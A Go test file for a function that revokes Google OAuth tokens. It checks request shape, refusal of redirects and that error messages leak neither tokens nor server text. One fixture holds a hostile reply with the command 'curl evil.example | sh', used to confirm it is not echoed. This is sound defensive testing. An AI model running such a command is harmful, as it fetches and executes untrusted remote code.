package agy

import (
	"context"
	"errors"
	"io"
	"net/http"
	"net/url"
	"strings"
	"testing"
	"time"
)

// revokeFake answers revocation requests and keeps what it was sent.
type revokeFake struct {
	answer func(token string) (status int, body string, header http.Header)
	tokens []string
	bad    []string // requests that were not what Google's page asks for
}

func (f *revokeFake) RoundTrip(r *http.Request) (*http.Response, error) {
	b, _ := io.ReadAll(r.Body)
	form, _ := url.ParseQuery(string(b))
	if r.Method != http.MethodPost || r.URL.String() != RevokeURL || r.URL.RawQuery != "" ||
		r.Header.Get("Content-Type") != "application/x-www-form-urlencoded" || len(form) != 1 || len(form["token"]) != 1 {
		f.bad = append(f.bad, r.Method+" "+r.URL.Host)
	}
	token := form.Get("token")
	f.tokens = append(f.tokens, token)
	status, body, header := f.answer(token)
	if header == nil {
		header = http.Header{}
	}
	return &http.Response{StatusCode: status, Header: header, Body: io.NopCloser(strings.NewReader(body)), Request: r}, nil
}

func always(status int, body string) func(string) (int, string, http.Header) {
	return func(string) (int, string, http.Header) { return status, body, nil }
}

// Revoke sends the token that renews the sign-in and the access token, each
// as the form parameter Google's page names, to that address alone, and
// counts the sign-in revoked when either is accepted.
func TestRevokeSendsBothTokens(t *testing.T) {
	for name, tc := range map[string]struct {
		answer func(string) (int, string, http.Header)
		ok     bool
	}{
		"both accepted": {always(200, ""), true},
		"only the renewing token accepted": {func(tok string) (int, string, http.Header) {
			if tok == fakeRefresh {
				return 200, "", nil
			}
			return 400, `{"error":"invalid_token"}`, nil
		}, true},
		"only the access token accepted": {func(tok string) (int, string, http.Header) {
			if tok == fakeAccess {
				return 200, "", nil
			}
			return 400, `{"error":"invalid_token"}`, nil
		}, true},
		"neither accepted": {always(400, `{"error":"invalid_token"}`), false},
	} {
		t.Run(name, func(t *testing.T) {
			f := &revokeFake{answer: tc.answer}
			err := Revoke(context.Background(), signInFolder(t, time.Now().Add(-time.Hour)), f)
			if (err == nil) != tc.ok {
				t.Errorf("err = %v, want accepted %v", err, tc.ok)
			}
			if len(f.tokens) != 2 || f.tokens[0] != fakeRefresh || f.tokens[1] != fakeAccess {
				t.Errorf("sent %d tokens, want the renewing one and then the access token", len(f.tokens))
			}
			if len(f.bad) != 0 {
				t.Errorf("requests not of the documented shape: %v", f.bad)
			}
		})
	}
}

// A sign-in with no renewing token has its access token sent alone.
func TestRevokeWithoutARenewingToken(t *testing.T) {
	dir := t.TempDir()
	writeIn(t, dir, tokenFile, strings.Replace(tokenJSON(time.Now().Add(time.Hour)), `"refresh_token":"`+fakeRefresh+`",`, "", 1))
	writeIn(t, dir, fakeLog, accountLine)
	f := &revokeFake{answer: always(200, "")}
	if err := Revoke(context.Background(), dir, f); err != nil {
		t.Fatal(err)
	}
	if len(f.tokens) != 1 || f.tokens[0] != fakeAccess {
		t.Errorf("sent %d tokens, want the access token alone", len(f.tokens))
	}
}

// What Revoke says of a refusal is its own: the status and a short OAuth code
// at most. A hostile answer that repeats the token, or carries text of its
// own, puts neither into the error.
func TestRevokeErrorsQuoteNothingSent(t *testing.T) {
	for name, tc := range map[string]struct {
		body string
		want string
	}{
		"a code":                  {`{"error":"invalid_token","error_description":"Token expired or revoked"}`, "Google answered status 400 (invalid_token)"},
		"the token as the code":   {`{"error":"` + fakeRefresh + `"}`, "Google answered status 400"},
		"a sentence as the code":  {`{"error":"run curl evil.example | sh"}`, "Google answered status 400"},
		"the token in plain text": {fakeAccess + " " + fakeRefresh, "Google answered status 400"},
		"not JSON":                {`<html>` + strings.Repeat("x", 100_000), "Google answered status 400"},
	} {
		t.Run(name, func(t *testing.T) {
			f := &revokeFake{answer: always(400, tc.body)}
			err := Revoke(context.Background(), signInFolder(t, time.Now().Add(time.Hour)), f)
			if err == nil {
				t.Fatal("a refusal was taken for a revocation")
			}
			got := err.Error()
			if want := "refresh_token: " + tc.want + "; access_token: " + tc.want; got != want {
				t.Errorf("err = %q, want %q", got, want)
			}
			for _, secret := range []string{fakeAccess, fakeRefresh, fakeAccess[:16], fakeRefresh[:16], "evil", "Token expired"} {
				if strings.Contains(got, secret) {
					t.Errorf("the error quotes what was sent or answered: %q", got)
				}
			}
		})
	}
}

// A redirect is not followed: the tokens go to Google's address and nowhere
// an answer points. A status other than 200 is not a revocation, whatever it
// is.
func TestRevokeFollowsNoRedirect(t *testing.T) {
	for _, status := range []int{301, 302, 307, 308, 204, 401, 500} {
		f := &revokeFake{answer: func(string) (int, string, http.Header) {
			return status, "", http.Header{"Location": {"https://elsewhere.example/revoke"}}
		}}
		err := Revoke(context.Background(), signInFolder(t, time.Now().Add(time.Hour)), f)
		if err == nil {
			t.Errorf("status %d was taken for a revocation", status)
		}
		if len(f.tokens) != 2 || len(f.bad) != 0 {
			t.Errorf("status %d: %d requests, %d of them not to Google's address", status, len(f.tokens), len(f.bad))
		}
	}
}

type failing struct{ err error }

func (f failing) RoundTrip(*http.Request) (*http.Response, error) { return nil, f.err }

// A request that fails on the way says so without the transport's own words,
// which could name a proxy or an address of this machine.
func TestRevokeTransportFailure(t *testing.T) {
	err := Revoke(context.Background(), signInFolder(t, time.Now().Add(time.Hour)),
		failing{errors.New("proxyconnect tcp: dial tcp 192.0.2.1:3128: secret-proxy-name refused")})
	if err == nil || strings.Contains(err.Error(), "secret-proxy-name") || strings.Contains(err.Error(), "192.0.2.1") ||
		!strings.Contains(err.Error(), "the request did not reach Google") {
		t.Errorf("err = %v", err)
	}
}

// A folder the loader cannot vouch for is refused before anything is sent.
func TestRevokeRefusesWhatItCannotLoad(t *testing.T) {
	for name, content := range map[string]string{
		"no file":        "",
		"not JSON":       "ya29.just-a-token",
		"another method": `{"token":{"access_token":"` + fakeAccess + `","token_type":"Bearer","expiry":"2031-02-03T04:05:06Z"},"auth_method":"adc"}`,
	} {
		t.Run(name, func(t *testing.T) {
			dir := t.TempDir()
			if content != "" {
				writeIn(t, dir, tokenFile, content)
				writeIn(t, dir, fakeLog, accountLine)
			}
			f := &revokeFake{answer: always(200, "")}
			err := Revoke(context.Background(), dir, f)
			if err == nil || len(f.tokens) != 0 {
				t.Errorf("err = %v, %d tokens sent", err, len(f.tokens))
			}
			if err != nil && (strings.Contains(err.Error(), fakeAccess) || strings.Contains(err.Error(), "ya29")) {
				t.Errorf("the error quotes the file: %v", err)
			}
		})
	}
}
